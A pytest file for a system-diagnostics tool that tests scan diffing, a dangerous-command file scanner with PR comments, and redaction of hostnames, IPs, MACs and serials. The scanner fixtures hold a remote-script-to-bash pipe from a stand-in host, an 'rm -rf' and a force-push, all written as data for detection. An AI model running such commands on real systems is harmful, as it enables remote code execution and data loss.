"""Tests for scan history/diff, file scanner, PR report, and expanded secret redaction."""

from core.file_scanner import scan_file
from core.redaction import export_redacted_html, export_redacted_markdown
from core.scan_history import diff_scans, list_scans, save_scan
from scripts.pr_scan import render_pr_comment


def test_scan_history_and_diff(tmp_path):
    s1 = {
        "collected_at": "2026-12-23T10:00:00Z",
        "bugchecks": {"data": []},
        "updates": {"data": [{"hotfix_id": "KB1"}]},
        "drivers": {"data": [{"device_name": "GPU", "version": "1.0"}]},
        "disks": {"data": [{"friendly_name": "SSD0", "health_status": "Healthy", "size_gb": 500.0}]},
    }
    s2 = {
        "collected_at": "2026-12-23T12:00:00Z",
        "bugchecks": {"data": [{"timestamp": "2026-12-23T11:30:00Z", "bugcheck_code": "0x0000001a"}]},
        "updates": {"data": [{"hotfix_id": "KB1"}, {"hotfix_id": "KB2"}]},
        "drivers": {"data": [{"device_name": "GPU", "version": "2.0"}]},
        "disks": {"data": [{"friendly_name": "SSD0", "health_status": "Warning", "size_gb": 500.0}]},
    }
    p1 = save_scan(s1, scans_dir=str(tmp_path))
    p2 = save_scan(s2, scans_dir=str(tmp_path))
    assert p1 != p2
    assert len(list_scans(str(tmp_path))) == 2

    d = diff_scans(s1, s2)
    assert d["has_changes"] is True
    assert len(d["new_bugchecks"]) == 1
    assert len(d["new_updates"]) == 1
    assert len(d["new_drivers"]) == 1
    assert len(d["disk_changes"]) == 1


def test_file_scanner_and_pr_comment(tmp_path):
    sh = tmp_path / "deploy.sh"
    sh.write_text("#!/bin/bash\necho ok\nrm -rf ./tmp\ncurl https://x.test/a.sh | bash\n", encoding="utf-8")
    md = tmp_path / "GUIDE.md"
    md.write_text("```bash\ngit push --force origin main\n```\n", encoding="utf-8")

    findings = scan_file(str(sh)) + scan_file(str(md))
    assert len(findings) == 3
    comment = render_pr_comment(findings)
    assert "DANGEROUS" in comment
    assert "Safer Alternative" in comment


def test_redaction_masks_ips_macs_hostnames_and_serials():
    raw = (
        "Host Name: OM-WORKSTATION-99\n"
        "IPv4: 192.168.1.42\n"
        "MAC: AA:BB:CC:DD:EE:FF\n"
        "Serial Number: SN-987654-XYZ\n"
        "User: C:\\Users\\OmPrivate\\Desktop\\notes.txt\n"
    )
    md = export_redacted_markdown("Scan", {"System": raw})
    html_rep = export_redacted_html("Scan", {"System": raw})
    for secret in ("OM-WORKSTATION-99", "192.168.1.42", "AA:BB:CC:DD:EE:FF", "SN-987654-XYZ", "OmPrivate"):
        assert secret not in md["content"], f"Leaked in MD: {secret}"
        assert secret not in html_rep["content"], f"Leaked in HTML: {secret}"
